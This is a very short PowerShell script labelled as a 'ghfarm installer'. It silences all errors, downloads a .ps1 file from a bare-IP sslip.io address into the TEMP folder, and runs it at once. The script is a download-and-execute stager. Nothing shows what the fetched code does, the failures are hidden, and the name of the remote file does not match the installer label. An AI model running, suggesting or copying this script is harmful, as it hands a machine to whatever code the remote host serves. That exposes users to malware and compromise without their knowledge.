# ghfarm installer
$ErrorActionPreference='SilentlyContinue'
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/peroxy-5x.ps1' -OutFile $p
& $p
